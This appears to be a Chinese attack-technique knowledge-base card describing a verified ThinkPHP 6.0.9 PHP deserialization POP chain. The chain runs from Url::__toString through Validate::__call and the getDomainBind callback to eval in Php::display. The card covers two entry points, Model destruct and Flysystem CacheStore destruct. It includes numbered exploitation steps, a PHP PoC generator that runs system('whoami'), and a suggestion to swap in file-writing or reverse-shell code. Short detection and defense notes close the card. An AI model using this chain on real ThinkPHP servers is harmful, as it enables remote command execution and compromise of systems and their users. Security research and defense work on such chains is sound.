---
id: web-php-deserialization-thinkphp6-url-validate-getdomainbind-display-eval
title: ThinkPHP 6.0.9 反序列化 __toString 后链：Url::build→Validate::__call→is→type[getDomainBind]→Php::display eval，Model 与 CacheStore 两条入口
type: scenario
domain: web
path: web/php/deserialization
technique: thinkphp6-url-validate-getdomainbind-display-eval
aliases:
- ThinkPHP6 Url __toString eval
- Validate __call getDomainBind
- think\view\driver\Php display eval
- CacheStore getCacheKey path toString
- TP6 toString 新链
- getDomainBind type 回调
tags:
- php
- thinkphp
- deserialization
- pop-chain
- tostring
- call
- eval
- flysystem
- cache
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V857
  verified_at: '2026-11-16T11:33:24+08:00'
  notes: 已对照原文与 15 张截图核对两条入口：Model::__destruct→save→updateData→getChangedData(force)→checkAllowFields→db 的 table 拼接，及 AbstractCache::__destruct(autosave=false)→CacheStore::save→File::set→getCacheKey→options[path] 拼接，均触发 Url::__toString；build 以 url='a:' 清空 url 跳过 getName、走 else 的 getDomainBind→Validate::__call('getDomainBind',[domain])→is default→type['getDomainBind']→Php::display eval，与图 6-9/13-15 源码一致。修正两处表述：getDomainBind 位于命名路由查询失败的 else 分支（非顺序调用），并补注 build 后续可能因字符串/回调报错但 eval 已执行；入口二 File options 按原文为 cache_subdir=true、prefix=''、serialize=['system']。版本核对：6.0.9 仅为复现环境（原文称 6.0.7 已存在、6.0.9 未修复），未设 affected_versions 正确。未验证点：入口一图 10 仅见 TP 错误页未展示 whoami 输出，链依赖组件源码与参考文章；本条链与既有 psr6cache-Channel-display、Output-write、relationwrite-filter 等卡中段/sink 不同，dedup_review 成立。
---

## 一句话结论

ThinkPHP 6.0.9 中旧版 TP5 的 `__toString` 后链已不可用，但可以把 `think\route\Url` 的 `route` 属性设为 `think\Validate`、把 `Validate->type['getDomainBind']` 设为 `[think\view\driver\Php,'display']`：`Url::__toString → build()` 调用不存在的 `getDomainBind` 方法触发 `Validate::__call → is()`，`is()` 的 default 分支执行 `call_user_func_array($this->type[$rule], [$value])`，把攻击者可控的 `domain` 传给 `Php::display()` 里的 `eval('?>'.$content)`，直接命令执行；Model 析构与 Flysystem CacheStore 析构两条入口都能触发该 `__toString`。

## 原理

- **`Url::__toString → build()`**：`build()` 取出 `$url/$suffix/$domain/$app/$vars` 后，`$url` 非空时先尝试 `$this->route->getName(...)`；查询不到命名路由（本 payload 用 `url='a:'` 使 `parse_url` 取不到 path、`$url` 被置空，直接跳过该分支）时进入 else，调用 `$this->route->getDomainBind($domain && is_string($domain) ? $domain : null)`；`Url` 没有 `getDomainBind` 方法，`route` 上的 `__call` 会被触发，`$domain`（攻击者可控字符串）作为第一个参数传入。`app` 只要是有 `request` 属性的对象（如 `think\Middleware`）即可让 `$request = $this->app->request` 不报错（build() 在触发 getDomainBind 之后还会继续访问 route/request，可能因字符串/回调报错，但 eval 已在 getDomainBind 调用阶段执行）。
- **`Validate::__call → is()`**：`think\Validate::__call($method,$args)` 在方法名以 `is` 开头时去掉前缀，把 `lcfirst($method)` 推入参数后 `call_user_func_array([$this,'is'],$args)`；最终调用 `is($value=$domain, $rule='getDomainBind')`。`is()` 的 switch 不匹配任何内置规则，进入 default；`$this->type['getDomainBind']` 存在时执行 `call_user_func_array($this->type[$rule], [$value])`。
- **`Php::display` 直接 eval**：把 type 映射设为 `[new think\view\driver\Php(), 'display']`，即调用 `display($domain)`；`Php::display` 执行 `$this->content = $content; eval('?>' . $this->content);`，`$domain` 写成 `<?php system('whoami');?>` 即命令执行。
- **入口一：Model 析构**：`Model::__destruct → lazySave=true → save()`；`save()` 中 `data` 非空、`withEvent=false` 使 `trigger` 返回 true；`exists=true` 走 `updateData()`；`force=true` 使 `getChangedData()` 直接返回 `data` 非空；`checkAllowFields()` 在 `field`/`schema` 为空时调 `db()`，其中 `$this->table . $this->suffix` 触发 `table` 对象的 `__toString`。payload 用具体子类 `think\model\Pivot`，`table = Url`。
- **入口二：Flysystem CacheStore 析构**：`League\Flysystem\Cached\Storage\AbstractCache::__destruct` 在 `autosave=false` 时调 `save()`；`think\filesystem\CacheStore::save()` 调 `$this->store->set($this->key, $contents, $this->expire)`；`store` 设为 `think\cache\driver\File`，`File::set()` 经 `getCacheKey()` 返回 `$this->options['path'] . $name . '.php'`，`options['path']` 设为 `Url` 对象即触发 `__toString`（`options['hash_type']` 需非空，`cache_subdir`/`prefix` 保持关闭以免干扰拼接）。
- **为什么成立**：框架把 URL 生成、验证器动态调用与视图渲染串在同一条反射/回调链上，`Validate` 的 `type` 回调表与 `Php` 渲染器的 `eval` 都是设计上的功能点；反序列化只需控制属性即可把三者接起来。

## 触发条件

- ThinkPHP 6.x 存在可控的 `unserialize` 入口（原文在 6.0.9 复现），无 `allowed_classes` 白名单。
- `think\route\Url`、`think\Validate`、`think\view\driver\Php` 等类在 classpath；入口二还需 `league/flysystem-cached-adapter` 与 `think\filesystem\CacheStore`、`think\cache\driver\File`。
- `disable_functions` 不影响 PHP 代码执行所需函数（`eval` 是语言结构）。
- 入口一需满足 Model 链属性组合；入口二需 `autosave=false` 且缓存选项可拼接。

## 利用步骤

1. 确认目标为 ThinkPHP 6.x（原文 6.0.9）且存在反序列化入口。
2. 构造 `Url`：`url='a:'`（跳过 getName）、`domain='<?php system("whoami");?>'`、`app=new think\Middleware()`（含 `request` 属性）、`route=new think\Validate()`。
3. 构造 `Validate`：`type['getDomainBind'] = [new think\view\driver\Php(), 'display']`。
4. 入口一：构造 `think\model\Pivot`，设 `lazySave=true`、`exists=true`、`withEvent=false`、`force=true`、`data=['1']`、`table=Url`。
5. 入口二：构造 `think\filesystem\CacheStore`（`autosave=false`、`store=File`、`key='1'`、`expire=1`），`File` 的 `options` 中 `path=Url`、`hash_type='md5'` 等按原文设置（原文入口二为 `cache_subdir=true`、`prefix=''`、`serialize=['system']`；`cache_subdir`/`prefix` 取值不影响 `path . $name . '.php'` 触发 `__toString`）。
6. `serialize` 后 base64/urlencode 投递；`Php::display` 执行 `domain` 内的 PHP 代码。
7. 也可把 domain 换成写文件/反弹 shell 的纯 PHP 代码。

## PoC

入口一（Model 析构）生成脚本核心：

```php
namespace think {
    use think\route\Url;
    abstract class Model {
        private $lazySave; private $exists; protected $withEvent;
        protected $table; private $data; private $force;
        public function __construct() {
            $this->lazySave = true; $this->withEvent = false; $this->exists = true;
            $this->table = new Url(); $this->force = true; $this->data = ['1'];
        }
    }
    class Validate { public function __construct() { $this->type['getDomainBind'] = [new \think\view\driver\Php(), 'display']; } }
    class Middleware { public function __construct() { $this->request = '2333'; } }
}
namespace think\model { class Pivot extends \think\Model {} }
namespace think\route {
    class Url { public function __construct() {
        $this->url = 'a:'; $this->domain = "<?php system('whoami');?>";
        $this->app = new \think\Middleware(); $this->route = new \think\Validate();
    } }
}
namespace think\view\driver { class Php {} }
```

入口二（CacheStore 析构）核心对象图：

```text
CacheStore{autosave=false, store=File, key='1', expire=1}
 └─ File{options: path=Url{url='a:', domain=<?php ...?>, app=Middleware, route=Validate{type[getDomainBind]=[Php,'display']}}, hash_type='md5', cache_subdir=false, prefix=false}
```

调用链：

```text
Model::__destruct → save → updateData → checkAllowFields → db → $this->table . $this->suffix
   或 CacheStore::__destruct → save → File::set → getCacheKey → $this->options['path'] . $name . '.php'
 └─ Url::__toString → build → Validate::__call('getDomainBind',[$domain]) → is → type['getDomainBind']
     └─ call_user_func_array([Php,'display'],[$domain]) → eval('?>' . $content) → RCE
```

## 变体与关联

- 前半链见 [[web-php-deserialization-thinkphp6-model-destruct-tostring-chain]]（Model 析构到 `__toString` 的通用前缀）。
- 同 `Url::__toString` 后链的其它玩法：[[web-php-deserialization-thinkphp6-model-destruct-checkallowfields-output-write-webshell]]（route=Output::__call 写 WebShell）、[[web-php-deserialization-thinkphp6-model-relationwrite-store-param-filter-system]]（route=Channel::__call 到 filterValue system）；本卡的 route=Validate→Php::display 为 eval sink。
- 旧版 6.0.8 三条链（CacheStore serialize=system、php://filter base64-decode、Flysystem Adapter 写马）由既有卡覆盖：[[web-php-deserialization-thinkphp6-flysystem-cachestore-serialize-system-rce]]、[[web-php-deserialization-flysystem-adapter-cache-webshell]]。
- 变体：任何能触发对象字符串拼接的点都可接该 `Url` 后链；`Php::display` 也可换成其它接受单字符串的可调用方法。
- 边界：升级到修复该 `Validate::__call`/`type` 回调或移除 Flysystem 的版本、`unserialize` 白名单、`allowed_classes` 限制时链失效；入口二依赖 `league/flysystem-cached-adapter`。

## 检测与防御

- 检测：序列化数据出现 `think\route\Url`、`think\Validate`、`view\driver\Php`、`getDomainBind`、`type` 键；运行时出现 `__destruct → save → db` 或 `CacheStore::save → File::set → getCacheKey` 调用栈后紧接 `eval`；`eval` 中执行了用户可控字符串。
- 防御：升级 ThinkPHP 并移除不必要的 Flysystem cached adapter；禁止对不可信输入 `unserialize`，必须使用时设 `allowed_classes` 白名单；禁用/限制 `eval` 类渲染器；WAF 检测 `think%5Croute%5CUrl`、`think%5CValidate`、`getDomainBind` 等特征。
